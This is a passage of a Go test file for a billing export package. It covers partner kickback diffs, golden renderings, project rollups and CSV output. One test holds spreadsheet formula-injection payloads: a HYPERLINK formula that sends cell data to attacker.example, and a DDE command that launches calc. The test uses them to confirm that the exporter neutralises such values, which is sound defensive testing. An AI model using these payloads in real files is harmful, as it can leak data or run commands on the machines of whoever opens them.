// takes the whole payout back, one it settles for the first time is owed whole,
// and one it re-stated unchanged is owed nothing.
func TestDiffKickbacks(t *testing.T) {
	cases := []struct {
		name         string
		old, current []export.Kickback
		want         []export.Kickback
	}{
		{
			name: "a kickback that changed, one that is gone and one that is new",
			old: []export.Kickback{
				kickback("partner-corp", "os-prod", projectID, relation1, "all", "0.100000", "126.48", "12.65"),
				kickback("partner-corp", "os-prod", projectID, relation2, "all", "0.100000", "50.00", "5.00"),
			},
			current: []export.Kickback{
				kickback("partner-corp", "os-prod", projectID, relation1, "all", "0.100000", "106.08", "10.61"),
				kickback("partner-corp", "os-prod", projectID, relation3, "all", "0.100000", "30.00", "3.00"),
			},
			want: []export.Kickback{
				kickback("partner-corp", "os-prod", projectID, relation1, "all", "0.100000", "-20.40", "-2.04"),
				kickback("partner-corp", "os-prod", projectID, relation2, "all", "0.100000", "-50.00", "-5.00"),
				kickback("partner-corp", "os-prod", projectID, relation3, "all", "0.100000", "30.00", "3.00"),
			},
		},
		{
			name: "two elements under one key are summed before the difference",
			old: []export.Kickback{
				kickback("partner-corp", "os-prod", projectID, relation1, "all", "0.100000", "126.48", "12.65"),
			},
			current: []export.Kickback{
				kickback("partner-corp", "os-prod", projectID, relation1, "all", "0.100000", "60.00", "6.00"),
				kickback("partner-corp", "os-prod", projectID, relation1, "all", "0.100000", "46.08", "4.61"),
			},
			want: []export.Kickback{
				kickback("partner-corp", "os-prod", projectID, relation1, "all", "0.100000", "-20.40", "-2.04"),
			},
		},
		{
			name: "a base that moved under an amount that did not",
			old: []export.Kickback{
				kickback("partner-corp", "os-prod", projectID, relation1, "all", "0.100000", "100.00", "10.00"),
				kickback("partner-corp", "os-prod", projectID, relation2, "all", "0.100000", "50.00", "5.00"),
			},
			current: []export.Kickback{
				kickback("partner-corp", "os-prod", projectID, relation1, "all", "0.100000", "100.04", "10.00"),
				kickback("partner-corp", "os-prod", projectID, relation2, "all", "0.100000", "60.00", "6.00"),
			},
			want: []export.Kickback{
				kickback("partner-corp", "os-prod", projectID, relation2, "all", "0.100000", "10.00", "1.00"),
			},
		},
		{
			name: "the partner and the project come from the side the key was read off",
			old: []export.Kickback{
				kickback("partner-old", "os-prod", projectID, relation1, "all", "0.100000", "100.00", "10.00"),
				kickback("partner-gone", "os-dr", "proj-789", relation2, "all", "0.050000", "20.00", "1.00"),
			},
			current: []export.Kickback{
				kickback("partner-new", "os-prod", projectID, relation1, "all", "0.100000", "150.00", "15.00"),
			},
			want: []export.Kickback{
				kickback("partner-gone", "os-dr", "proj-789", relation2, "all", "0.050000", "-20.00", "-1.00"),
				kickback("partner-new", "os-prod", projectID, relation1, "all", "0.100000", "50.00", "5.00"),
			},
		},
		{
			name: "two sides that settle the same",
			old: []export.Kickback{
				kickback("partner-corp", "os-prod", projectID, relation1, "all", "0.100000", "126.48", "12.65"),
			},
			current: []export.Kickback{
				kickback("partner-corp", "os-prod", projectID, relation1, "all", "0.100000", "126.48", "12.65"),
			},
		},
		{name: "two sides that settle nothing"},
		{
			// Fed in the reverse of the order they come back in, over every column
			// the order reads: the partner, the statement, the relation, the scope
			// and the rate. No two of them agree on the amount either, so a column
			// the order dropped hands them back in another order rather than in
			// this one by luck.
			name: "a settlement over two partners and six keys",
			current: []export.Kickback{
				kickback("partner-two", "os-prod", projectID, relation1, "all", "0.020000", "500.00", "10.00"),
				kickback("partner-corp", "os-prod", projectID, relation2, "all", "0.100000", "50.00", "5.00"),
				kickback("partner-corp", "os-prod", projectID, relation1, "openstack.instance",
					"0.200000", "10.00", "2.00"),
				kickback("partner-corp", "os-prod", projectID, relation1, "openstack.instance",
					"0.100000", "50.00", "5.00"),
				kickback("partner-corp", "os-prod", projectID, relation1, "all", "0.100000", "100.00", "10.00"),
				kickback("partner-corp", "os-dr", projectID, relation1, "all", "0.100000", "300.00", "30.00"),
			},
			want: []export.Kickback{
				kickback("partner-corp", "os-dr", projectID, relation1, "all", "0.100000", "300.00", "30.00"),
				kickback("partner-corp", "os-prod", projectID, relation1, "all", "0.100000", "100.00", "10.00"),
				kickback("partner-corp", "os-prod", projectID, relation1, "openstack.instance",
					"0.100000", "50.00", "5.00"),
				kickback("partner-corp", "os-prod", projectID, relation1, "openstack.instance",
					"0.200000", "10.00", "2.00"),
				kickback("partner-corp", "os-prod", projectID, relation2, "all", "0.100000", "50.00", "5.00"),
				kickback("partner-two", "os-prod", projectID, relation1, "all", "0.020000", "500.00", "10.00"),
			},
		},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got := export.DiffKickbacks(c.old, c.current)
			// Two sides that agree yield nil rather than an empty slice, which is
			// what a report iterates over without a case for the missing value.
			if len(c.want) == 0 && got != nil {
				t.Fatalf("DiffKickbacks() = %v, want nil", got)
			}
			rows, want := kickbackRows(got), kickbackRows(c.want)
			if !reflect.DeepEqual(rows, want) {
				t.Errorf("DiffKickbacks() = %v, want %v", rows, want)
			}
		})
	}
}

// TestKickbacksGolden pins the bytes both renderers produce, over a settlement
// and over the correction of one. The document is what a partner is paid
// against, so a change to a member, a column, an order or a scale is a change
// to somebody's payout: it has to show up here rather than in their next
// remittance.
func TestKickbacksGolden(t *testing.T) {
	cases := []struct {
		name   string
		render func(run export.Run) ([]byte, error)
		run    func(t *testing.T) export.Run
		golden string
	}{
		{
			name:   "the document of a settlement",
			render: export.KickbacksJSON,
			run:    kickbackRun,
			golden: "regular.json",
		},
		{
			name:   "the table of a settlement",
			render: export.KickbacksCSV,
			run:    kickbackRun,
			golden: "regular.csv",
		},
		{
			name:   "the document of a correction",
			render: export.KickbacksJSON,
			run:    kickbackCorrectionRun,
			golden: "correction.json",
		},
		{
			name:   "the table of a correction",
			render: export.KickbacksCSV,
			run:    kickbackCorrectionRun,
			golden: "correction.csv",
		},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got, err := c.render(c.run(t))
			if err != nil {
				t.Fatalf("rendering the settlement: %v", err)
			}
			want := read(t, filepath.Join("testdata", "golden", "kickbacks", c.golden))
			if !bytes.Equal(got, want) {
				t.Errorf("%s =\n%s\nwant\n%s", c.golden, got, want)
			}
		})
	}
}

// TestKickbacksJSONWithoutKickbacks pins what a run that owes nobody renders: a
// beneficiary list that is empty rather than null. An empty list is one a
// partner's importer iterates over without a case for the missing value.
func TestKickbacksJSONWithoutKickbacks(t *testing.T) {
	cases := []struct {
		name string
		run  func(t *testing.T) export.Run
	}{
		{name: "a run that settled nothing", run: regularRun},
		{
			name: "a run whose settlement is nil",
			run: func(t *testing.T) export.Run {
				run := kickbackRun(t)
				run.Kickbacks = nil
				return run
			},
		},
		{
			name: "a run whose settlement is empty",
			run: func(t *testing.T) export.Run {
				run := kickbackRun(t)
				run.Kickbacks = []export.Kickback{}
				return run
			},
		},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			body, err := export.KickbacksJSON(c.run(t))
			if err != nil {
				t.Fatalf("KickbacksJSON() error = %v, want nil", err)
			}
			if want := `"beneficiaries": []`; !strings.Contains(string(body), want) {
				t.Errorf("KickbacksJSON() =\n%s\nwant it to carry %s", body, want)
			}
		})
	}
}

// TestKickbacksCSVWithoutRows pins the header-only table, for the reason
// TestCSVFilesWithoutRows pins the other two.
func TestKickbacksCSVWithoutRows(t *testing.T) {
	body, err := export.KickbacksCSV(regularRun(t))
	if err != nil {
		t.Fatalf("KickbacksCSV() error = %v, want nil", err)
	}
	if got, want := string(body), kickbacksHeader+"\n"; got != want {
		t.Errorf("KickbacksCSV() = %q, want %q", got, want)
	}
}

// TestKickbacksRenderInOneOrder pins that the bytes are a function of what the
// run settles rather than of the order the kickbacks were handed over in. The
// loader orders them, and a report a partner reconciles against the month
// before it has to read the same either way.
func TestKickbacksRenderInOneOrder(t *testing.T) {
	cases := []struct {
		name   string
		render func(run export.Run) ([]byte, error)
	}{
		{name: "the document", render: export.KickbacksJSON},
		{name: "the table", render: export.KickbacksCSV},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			want, err := c.render(kickbackRun(t))
			if err != nil {
				t.Fatalf("rendering the settlement: %v", err)
			}
			reversed := kickbackRun(t)
			slices.Reverse(reversed.Kickbacks)

			got, err := c.render(reversed)
			if err != nil {
				t.Fatalf("rendering the reversed settlement: %v", err)
			}
			if !bytes.Equal(got, want) {
				t.Errorf("the reversed settlement renders\n%s\nwant\n%s", got, want)
			}
		})
	}
}

// TestKickbacksCSVRefusesAFormulaToTheSpreadsheet pins the identifier columns
// of the settlement table, for the reason the rated.csv case above pins its
// own. A beneficiary and a scope come out of an adjustments document, a cloud
// and a project id out of an event stream, and this table is the one whoever
// pays the partners opens in a spreadsheet.
func TestKickbacksCSVRefusesAFormulaToTheSpreadsheet(t *testing.T) {
	const (
		formula  = `=HYPERLINK("http://attacker.example/"&A1,"invoice")`
		command  = `@SUM(1+9)*cmd|' /c calc'!A1`
		plus     = "+1+1"
		minus    = "-1+1"
		tabbed   = "\t=1+1"
		returned = "\r=1+1"
	)

	cases := []struct {
		name   string
		column int
		set    func(kickback *export.Kickback, value string)
	}{
		{name: "beneficiary", column: 5, set: func(k *export.Kickback, v string) { k.Beneficiary = v }},
		{name: "cloud", column: 6, set: func(k *export.Kickback, v string) { k.Cloud = v }},
		{name: "project_id", column: 7, set: func(k *export.Kickback, v string) { k.ProjectID = v }},
		{name: "scope", column: 9, set: func(k *export.Kickback, v string) { k.Scope = v }},
	}

	for _, c := range cases {
		for _, value := range []string{formula, command, plus, minus, tabbed, returned} {
			t.Run(c.name+" holding "+value, func(t *testing.T) {
				run := kickbackRun(t)
				entry := run.Kickbacks[0]
				c.set(&entry, value)
				run.Kickbacks = []export.Kickback{entry}

				rows := kickbackTable(t, run)
				if len(rows) != 2 {
					t.Fatalf("the table holds %d rows, want the header and one kickback", len(rows))
				}
				// The value reaches an importer whole, under the prefix that keeps a
				// spreadsheet from evaluating it.
				if got, want := rows[1][c.column], "'"+value; got != want {
					t.Errorf("%s = %q, want %q", c.name, got, want)
				}
			})
		}
	}

	t.Run("the amount a correction takes back keeps its minus", func(t *testing.T) {
		rows := kickbackTable(t, kickbackCorrectionRun(t))
		// Column twelve is amount, on the first row the order returns, which is the
		// difference over customer-proj-1. It is a number, so it does not go
		// through the prefix: a leading minus there is what the partner owes back.
		if got, want := rows[1][12], "-2.04"; got != want {
			t.Errorf("amount = %q, want %q", got, want)
		}
	})
}

// TestBuildRollup pins what an export sums under a meta-project or a partner.
// A group's total is the sum of the member totals it lists, so a member counted
// twice, one left out, or one summed under a target it is not related to is a
// number the customer reconciles their projects against and does not arrive at.
func TestBuildRollup(t *testing.T) {
	cases := []struct {
		name         string
		correction   bool
		billed       []billedTotal
		relationType string
		projects     []source.Project
		relations    []source.Relation
		want         []rollupGroupRow
	}{
		{
			name: "two meta-projects over the three projects they hold",
			billed: []billedTotal{
				{key: drStatementKey, total: "22.32"},
				{key: alphaStatementKey, total: "520.80"},
				{key: betaStatementKey, total: "100.00"},
			},
			relationType: "member_of",
			projects: []source.Project{
				registryProject(metaAlphaID, "meta", "meta", "customer-alpha"),
				registryProject(metaBetaID, "meta", "meta", "customer-beta"),
				registryProject(drProjectID, "openstack", "os-dr", "proj-789"),
				registryProject(teamAlphaID, "openstack", "os-prod", "team-alpha"),
				registryProject(teamBetaID, "openstack", "os-prod", "team-beta"),
			},
			relations: []source.Relation{
				relationOf(alphaMemberID, teamAlphaID, metaAlphaID, "member_of"),
				relationOf(betaMemberID, teamBetaID, metaAlphaID, "member_of"),
				relationOf(drMemberID, drProjectID, metaBetaID, "member_of"),
			},
			want: []rollupGroupRow{
				{
					key: "meta/customer-alpha", cloud: "meta", projectID: "customer-alpha",
					platform: "meta", total: "620.80", currency: currency,
					members: []rollupMemberRow{
						{
							statementKey: alphaStatementKey, cloud: "os-prod", projectID: "team-alpha",
							total: "520.80", currency: currency,
						},
						{
							statementKey: betaStatementKey, cloud: "os-prod", projectID: "team-beta",
							total: "100.00", currency: currency,
						},
					},
				},
				{
					key: "meta/customer-beta", cloud: "meta", projectID: "customer-beta",
					platform: "meta", total: "22.32", currency: currency,
					members: []rollupMemberRow{
						{
							statementKey: drStatementKey, cloud: "os-dr", projectID: "proj-789",
							total: "22.32", currency: currency,
						},
					},
				},
			},
		},
		{
			// The membership was closed mid-month and opened again, which is how WP
			// 5.2 changes a rate, and both relations overlap the period. Summing the
			// statement once per relation would bill the customer the project twice.
			name:         "a membership replaced inside the month is one member",
			billed:       []billedTotal{{key: alphaStatementKey, total: "520.80"}},
			relationType: "member_of",
			projects: []source.Project{
				registryProject(metaAlphaID, "meta", "meta", "customer-alpha"),
				registryProject(teamAlphaID, "openstack", "os-prod", "team-alpha"),
			},
			relations: []source.Relation{
				closedAt(relationOf(alphaMemberID, teamAlphaID, metaAlphaID, "member_of"), midMarch),
				openedAt(relationOf(alphaSecondID, teamAlphaID, metaAlphaID, "member_of"), midMarch),
			},
			want: []rollupGroupRow{{
				key: "meta/customer-alpha", cloud: "meta", projectID: "customer-alpha",
				platform: "meta", total: "520.80", currency: currency,
				members: []rollupMemberRow{{
					statementKey: alphaStatementKey, cloud: "os-prod", projectID: "team-alpha",
					total: "520.80", currency: currency,
				}},
			}},
		},
		{
			// The two groups sum to 1041.60 over a run that billed 520.80: the
			// rollups of one export are not disjoint, and adding them up is not a
			// second reading of the month.
			name:         "a project of two meta-projects is summed under both",
			billed:       []billedTotal{{key: alphaStatementKey, total: "520.80"}},
			relationType: "member_of",
			projects: []source.Project{
				registryProject(metaAlphaID, "meta", "meta", "customer-alpha"),
				registryProject(metaBetaID, "meta", "meta", "customer-beta"),
				registryProject(teamAlphaID, "openstack", "os-prod", "team-alpha"),
			},
			relations: []source.Relation{
				relationOf(alphaMemberID, teamAlphaID, metaAlphaID, "member_of"),
				relationOf(betaMemberID, teamAlphaID, metaBetaID, "member_of"),
			},
			want: []rollupGroupRow{
				{
					key: "meta/customer-alpha", cloud: "meta", projectID: "customer-alpha",
					platform: "meta", total: "520.80", currency: currency,
					members: []rollupMemberRow{{
						statementKey: alphaStatementKey, cloud: "os-prod", projectID: "team-alpha",
						total: "520.80", currency: currency,
					}},
				},
				{
					key: "meta/customer-beta", cloud: "meta", projectID: "customer-beta",
					platform: "meta", total: "520.80", currency: currency,
					members: []rollupMemberRow{{
						statementKey: alphaStatementKey, cloud: "os-prod", projectID: "team-alpha",
						total: "520.80", currency: currency,
					}},
				},
			},
		},
		{
			name:         "a managed_by rollup sums under the partner",
			billed:       []billedTotal{{key: alphaStatementKey, total: "520.80"}},
			relationType: "managed_by",
			projects: []source.Project{
				registryProject(partnerCorpID, "partner", "partner", "partner-corp"),
				registryProject(teamAlphaID, "openstack", "os-prod", "team-alpha"),
			},
			relations: []source.Relation{
				relationOf(alphaManagedID, teamAlphaID, partnerCorpID, "managed_by"),
			},
			want: []rollupGroupRow{{
				key: "partner/partner-corp", cloud: "partner", projectID: "partner-corp",
				platform: "partner", total: "520.80", currency: currency,
				members: []rollupMemberRow{{
					statementKey: alphaStatementKey, cloud: "os-prod", projectID: "team-alpha",
					total: "520.80", currency: currency,
				}},
			}},
		},
		{
			// team-beta is related to customer-beta and the run billed it nothing,
			// so customer-beta is no group at all: a document reporting a total of
			// zero would read as a customer that used nothing rather than as one
			// this month has no statements for.
			name:         "a member the run billed nothing opens no group",
			billed:       []billedTotal{{key: alphaStatementKey, total: "520.80"}},
			relationType: "member_of",
			projects: []source.Project{
				registryProject(metaAlphaID, "meta", "meta", "customer-alpha"),
				registryProject(metaBetaID, "meta", "meta", "customer-beta"),
				registryProject(teamAlphaID, "openstack", "os-prod", "team-alpha"),
				registryProject(teamBetaID, "openstack", "os-prod", "team-beta"),
			},
			relations: []source.Relation{
				relationOf(alphaMemberID, teamAlphaID, metaAlphaID, "member_of"),
				relationOf(betaMemberID, teamBetaID, metaBetaID, "member_of"),
			},
			want: []rollupGroupRow{{
				key: "meta/customer-alpha", cloud: "meta", projectID: "customer-alpha",
				platform: "meta", total: "520.80", currency: currency,
				members: []rollupMemberRow{{
					statementKey: alphaStatementKey, cloud: "os-prod", projectID: "team-alpha",
					total: "520.80", currency: currency,
				}},
			}},
		},
		{
			// proj-real is not virtual, and the run billed team-beta nothing, so the
			// relation reaching it adds no member and is not judged for it either: a
			// registry row of a project this run has no statement for refuses no
			// month it has no part in.
			name:         "a relation to a project which is not virtual the run billed nothing for",
			billed:       []billedTotal{{key: alphaStatementKey, total: "520.80"}},
			relationType: "member_of",
			projects: []source.Project{
				registryProject(metaAlphaID, "meta", "meta", "customer-alpha"),
				registryProject(realTargetID, "openstack", "os-prod", "proj-real"),
				registryProject(teamAlphaID, "openstack", "os-prod", "team-alpha"),
				registryProject(teamBetaID, "openstack", "os-prod", "team-beta"),
			},
			relations: []source.Relation{
				relationOf(alphaMemberID, teamAlphaID, metaAlphaID, "member_of"),
				relationOf(betaMemberID, teamBetaID, realTargetID, "member_of"),
			},
			want: []rollupGroupRow{{
				key: "meta/customer-alpha", cloud: "meta", projectID: "customer-alpha",
				platform: "meta", total: "520.80", currency: currency,
				members: []rollupMemberRow{{
					statementKey: alphaStatementKey, cloud: "os-prod", projectID: "team-alpha",
					total: "520.80", currency: currency,
				}},
			}},
		},
		{
			name:         "a registry that relates none of the billed projects",
			billed:       []billedTotal{{key: alphaStatementKey, total: "520.80"}},
			relationType: "member_of",
			projects: []source.Project{
				registryProject(teamAlphaID, "openstack", "os-prod", "team-alpha"),
			},
			want: []rollupGroupRow{},
		},
		{
			name:         "a run that billed nobody over three memberships",
			relationType: "member_of",
			projects: []source.Project{
				registryProject(metaAlphaID, "meta", "meta", "customer-alpha"),
				registryProject(metaBetaID, "meta", "meta", "customer-beta"),
				registryProject(drProjectID, "openstack", "os-dr", "proj-789"),
				registryProject(teamAlphaID, "openstack", "os-prod", "team-alpha"),
				registryProject(teamBetaID, "openstack", "os-prod", "team-beta"),
			},
			relations: []source.Relation{
				relationOf(alphaMemberID, teamAlphaID, metaAlphaID, "member_of"),
				relationOf(betaMemberID, teamBetaID, metaAlphaID, "member_of"),
				relationOf(drMemberID, drProjectID, metaBetaID, "member_of"),
			},
			want: []rollupGroupRow{},
		},
		{
			// The credit notes of a correction are stored under the keys the
			// statements were, so a rollup of one sums to what the customer is owed
			// back rather than to what they were billed.
			name:       "a correction sums its credits to a negative total",
			correction: true,
			billed: []billedTotal{
				{key: alphaStatementKey, total: "-24.00"},
				{key: betaStatementKey, total: "-1.50"},
			},
			relationType: "member_of",
			projects: []source.Project{
				registryProject(metaAlphaID, "meta", "meta", "customer-alpha"),
				registryProject(teamAlphaID, "openstack", "os-prod", "team-alpha"),
				registryProject(teamBetaID, "openstack", "os-prod", "team-beta"),
			},
			relations: []source.Relation{
				relationOf(alphaMemberID, teamAlphaID, metaAlphaID, "member_of"),
				relationOf(betaMemberID, teamBetaID, metaAlphaID, "member_of"),
			},
			want: []rollupGroupRow{{
				key: "meta/customer-alpha", cloud: "meta", projectID: "customer-alpha",
				platform: "meta", total: "-25.50", currency: currency,
				members: []rollupMemberRow{
					{
						statementKey: alphaStatementKey, cloud: "os-prod", projectID: "team-alpha",
						total: "-24.00", currency: currency,
					},
					{
						statementKey: betaStatementKey, cloud: "os-prod", projectID: "team-beta",
						total: "-1.50", currency: currency,
					},
				},
			}},
		},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			run := regularRun(t)
			if c.correction {
				run = correctionRun(t)
			}
			run.Statements = statementsOf(c.billed...)

			rollup, err := export.BuildRollup(run, c.relationType, c.projects, c.relations)
			if err != nil {
				t.Fatalf("BuildRollup() error = %v, want nil", err)
			}
			if rollup.RelationType != c.relationType {
				t.Errorf("RelationType = %q, want %q", rollup.RelationType, c.relationType)
			}
			// Non-nil whatever the registry held, so a reader renders an empty list
			// rather than a null: a run that rolls up to nothing said so.
			if rollup.Groups == nil {
				t.Fatalf("Groups = nil, want an empty list")
			}
			if got := rollupRows(rollup.Groups); !reflect.DeepEqual(got, c.want) {
				t.Errorf("BuildRollup() = %v, want %v", got, c.want)
			}
		})
	}
}

// TestBuildRollupRefusals pins what a rollup nothing can be summed from
// reports. Every one of them would otherwise produce a document that reads like
// a total: a customer's projects under a partner's name, a group missing the
// member whose registry row was not read, one under a project that carries a
// statement of its own, or two currencies added together.
func TestBuildRollupRefusals(t *testing.T) {
	cases := []struct {
		name         string
		billed       []statements.Statement
		relationType string
		projects     []source.Project
		relations    []source.Relation
		wantErr      string
		exact        bool
		// refused is whether the error is ErrRollupRefused: the registry's
		// doing rather than the caller's.
		refused bool
	}{
		{
			name:         "a relation type that reaches no virtual project",
			relationType: "infrastructure_tenant",
			wantErr:      `the rollup relation type "infrastructure_tenant" is not member_of or managed_by`,
			exact:        true,
		},
		{
			name:    "no relation type at all",
			wantErr: `the rollup relation type "" is not member_of or managed_by`,
			exact:   true,
		},
		{
			name:         "a relation of another type among the ones handed in",
			billed:       statementsOf(billedTotal{key: alphaStatementKey, total: "520.80"}),
			relationType: "member_of",
			projects: []source.Project{
				registryProject(partnerCorpID, "partner", "partner", "partner-corp"),
				registryProject(teamAlphaID, "openstack", "os-prod", "team-alpha"),
			},
			relations: []source.Relation{
				relationOf(alphaManagedID, teamAlphaID, partnerCorpID, "managed_by"),
			},
			wantErr: "is of type managed_by, and the rollup is over member_of",
		},
		{
			name:         "a relation whose source the registry snapshot does not hold",
			billed:       statementsOf(billedTotal{key: alphaStatementKey, total: "520.80"}),
			relationType: "member_of",
			projects: []source.Project{
				registryProject(metaAlphaID, "meta", "meta", "customer-alpha"),
			},
			relations: []source.Relation{
				relationOf(alphaMemberID, strangerID, metaAlphaID, "member_of"),
			},
			wantErr: "names the project " + strangerID.String() + ", which the registry snapshot does not hold",
		},
		{
			name:         "a relation whose target the registry snapshot does not hold",
			billed:       statementsOf(billedTotal{key: alphaStatementKey, total: "520.80"}),
			relationType: "member_of",
			projects: []source.Project{
				registryProject(teamAlphaID, "openstack", "os-prod", "team-alpha"),
			},
			relations: []source.Relation{
				relationOf(alphaStrangerID, teamAlphaID, strangerID, "member_of"),
			},
			wantErr: "names the project " + strangerID.String() + ", which the registry snapshot does not hold",
		},
		{
			// proj-real owns resources and carries a statement of its own, which a
			// group under it would leave out of the total it reports.
			name:         "a relation that reaches a project which is not virtual",
			billed:       statementsOf(billedTotal{key: alphaStatementKey, total: "520.80"}),
			relationType: "member_of",
			projects: []source.Project{
				registryProject(realTargetID, "openstack", "os-prod", "proj-real"),
				registryProject(teamAlphaID, "openstack", "os-prod", "team-alpha"),
			},
			relations: []source.Relation{
				relationOf(alphaMemberID, teamAlphaID, realTargetID, "member_of"),
			},
			wantErr: `reaches os-prod/proj-real, whose platform "openstack" is not meta or partner`,
			refused: true,
		},
		{
			name: "two members of one meta-project billed in two currencies",
			billed: []statements.Statement{
				{
					Key: alphaStatementKey, Document: []byte("{}"),
					Total: decimal.RequireFromString("520.80"), Currency: currency,
				},
				{
					Key: betaStatementKey, Document: []byte("{}"),
					Total: decimal.RequireFromString("100.00"), Currency: "USD",
				},
			},
			relationType: "member_of",
			projects: []source.Project{
				registryProject(metaAlphaID, "meta", "meta", "customer-alpha"),
				registryProject(teamAlphaID, "openstack", "os-prod", "team-alpha"),
				registryProject(teamBetaID, "openstack", "os-prod", "team-beta"),
			},
			relations: []source.Relation{
				relationOf(alphaMemberID, teamAlphaID, metaAlphaID, "member_of"),
				relationOf(betaMemberID, teamBetaID, metaAlphaID, "member_of"),
			},
			wantErr: "the rollup of meta/customer-alpha holds statements in EUR and in USD",
			exact:   true,
			refused: true,
		},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			run := regularRun(t)
			run.Statements = c.billed

			_, err := export.BuildRollup(run, c.relationType, c.projects, c.relations)
			if err == nil {
				t.Fatalf("BuildRollup() error = nil, want %q", c.wantErr)
			}
			if got := errors.Is(err, export.ErrRollupRefused); got != c.refused {
				t.Errorf("errors.Is(%v, ErrRollupRefused) = %t, want %t", err, got, c.refused)
			}
			if c.exact {
				if got := err.Error(); got != c.wantErr {
					t.Errorf("BuildRollup() error = %q, want %q", got, c.wantErr)
				}
				return
			}
			if !strings.Contains(err.Error(), c.wantErr) {
				t.Errorf("BuildRollup() error = %v, want it to hold %q", err, c.wantErr)
			}
		})
	}
}

// TestRollupFileName pins the names a group's document is written under. The
// key of a target escapes its two halves and the file name escapes that key
// again, the way a statement's name does, so two targets never meet in one file.
func TestRollupFileName(t *testing.T) {
	t.Run("a group is named after the key of its target", func(t *testing.T) {
		got := export.RollupFileName("meta/customer-alpha")
		if want := "rollup-meta%2Fcustomer-alpha.json"; got != want {
			t.Errorf("RollupFileName() = %q, want %q", got, want)
		}
	})

	t.Run("a target that holds a slash keeps it out of the name", func(t *testing.T) {
		got := export.RollupFileName(statements.Key("meta", "a/b"))
		if want := "rollup-meta%2Fa%252Fb.json"; got != want {
			t.Errorf("RollupFileName() = %q, want %q", got, want)
		}
	})

	t.Run("a key past what a file name holds is named after its digest", func(t *testing.T) {
		// nameMax is what POSIX guarantees a file name holds, and os.CreateTemp
		// appends a pattern to the name before the rename, so a name has to stay
		// under it with room to spare.
		const nameMax = 255

		got := export.RollupFileName(statements.Key("meta", strings.Repeat("p", 500)))
		if len(got) >= nameMax {
			t.Errorf("RollupFileName() = %q, which is %d bytes and past the %d a name holds",
				got, len(got), nameMax)
		}
		if !strings.HasPrefix(got, "rollup-") || !strings.HasSuffix(got, ".json") {
			t.Errorf("RollupFileName() = %q, want it to start with rollup- and end in .json", got)
		}
		// The name is a function of the key: exporting one finalized run twice
		// yields the same file either way.
		if again := export.RollupFileName(statements.Key("meta", strings.Repeat("p", 500))); again != got {
			t.Errorf("RollupFileName() = %q on the second call, want the %q of the first", again, got)
		}
	})
}

// TestRollupCSV pins the table a rollup renders. The identifiers come out of an
// event stream and a registry, and this is the file whoever reports to the
// customer opens in a spreadsheet, so they carry the prefix that keeps it from
// evaluating them, for the reason the rated.csv case gives.
func TestRollupCSV(t *testing.T) {
	t.Run("a group and the member under it", func(t *testing.T) {
		run := regularRun(t)
		run.Rollup = &export.Rollup{
			RelationType: "member_of",
			Groups: []export.RollupGroup{{
				Key:       statements.Key("meta", "-customer"),
				Cloud:     "meta",
				ProjectID: "-customer",
				Platform:  "meta",
				Members: []export.RollupMember{{
					StatementKey: statements.Key("os-prod", `=HYPERLINK("x")`),
					Cloud:        "os-prod",
					ProjectID:    `=HYPERLINK("x")`,
					Total:        decimal.RequireFromString("-24.00"),
					Currency:     currency,
				}},
				Total:    decimal.RequireFromString("-24.00"),
				Currency: currency,
			}},
		}

		rows := rollupTable(t, run)
		if len(rows) != 2 {
			t.Fatalf("the table holds %d rows, want the header and one member", len(rows))
		}
		if got := strings.Join(rows[0], ","); got != rollupHeader {
			t.Errorf("the header of %s = %q, want %q", rollupCSVFile, got, rollupHeader)
		}
		// Column nine is the member's project id and column seven the target's.
		// Both reach an importer whole, under the apostrophe a spreadsheet reads
		// as "this is text".
		if got, want := rows[1][9], `'=HYPERLINK("x")`; got != want {
			t.Errorf("project_id = %q, want %q", got, want)
		}
		if got, want := rows[1][7], "'-customer"; got != want {
			t.Errorf("target_project_id = %q, want %q", got, want)
		}
		// Column ten is the total. It is a number, so it does not go through the
		// prefix: a leading minus there is what the correction credits.
		if got, want := rows[1][10], "-24.00"; got != want {
			t.Errorf("total = %q, want %q", got, want)
		}
	})

	empty := []struct {
		name   string
		rollup *export.Rollup
	}{
		{name: "an export without a rollup"},
		{name: "a rollup that holds no group", rollup: &export.Rollup{
			RelationType: "member_of",
			Groups:       []export.RollupGroup{},
		}},
	}
	for _, c := range empty {
		t.Run(c.name+" renders the header alone", func(t *testing.T) {
			run := regularRun(t)
			run.Rollup = c.rollup

			body, err := export.RollupCSV(run)
			if err != nil {
				t.Fatalf("RollupCSV() error = %v, want nil", err)
			}
			if got, want := string(body), rollupHeader+"\n"; got != want {
				t.Errorf("%s = %q, want %q", rollupCSVFile, got, want)
			}
		})
	}
}

// jsonFiles, csvFiles and xlsxFiles are the three writers over one directory, as
// the cases hand them around.
func jsonFiles(dir string) export.BillingExporter { return export.JSONFiles{Dir: dir} }

func csvFiles(dir string) export.BillingExporter { return export.CSVFiles{Dir: dir} }

func xlsxFiles(dir string) export.BillingExporter { return export.XLSXFiles{Dir: dir} }

// writers is the three file writers, the first file each of them writes, which
// is the one a failing directory fails on, and a run each of them writes: the
// workbook writer refuses a run without the member_of rollup.
func writers() []struct {
	name   string
	writer func(dir string) export.BillingExporter
	first  string
	run    func(t *testing.T) export.Run
} {
	return []struct {
		name   string
		writer func(dir string) export.BillingExporter
		first  string
		run    func(t *testing.T) export.Run
	}{
		{name: "the JSON writer", writer: jsonFiles, first: drStatementFile, run: regularRun},
		{name: "the CSV writer", writer: csvFiles, first: ratedFile, run: regularRun},
		{name: "the workbook writer", writer: xlsxFiles, first: "run.xlsx", run: workbookRun},
	}
}

// assertGolden compares an export directory against a golden one: the names it
// holds, and every file byte for byte. The name check is what catches a file
// the writer should not have written and a temporary one it left behind.
func assertGolden(t *testing.T, dir, golden string, files []string) {
	t.Helper()

	assertNames(t, dir, files)
	for _, file := range files {
		got := read(t, filepath.Join(dir, file))
		want := read(t, filepath.Join("testdata", "golden", golden, file))
		if !bytes.Equal(got, want) {
			t.Errorf("%s =\n%s\nwant\n%s", file, got, want)
		}
	}
}

// assertNames holds a directory to the files it should hold, and nothing else.
func assertNames(t *testing.T, dir string, files []string) {
	t.Helper()

	want := slices.Sorted(slices.Values(files))
	if got := names(t, dir); !slices.Equal(got, want) {
		t.Fatalf("the directory holds %v, want %v", got, want)
	}
}

// names lists a directory, in the order os.ReadDir sorts it.
func names(t *testing.T, dir string) []string {
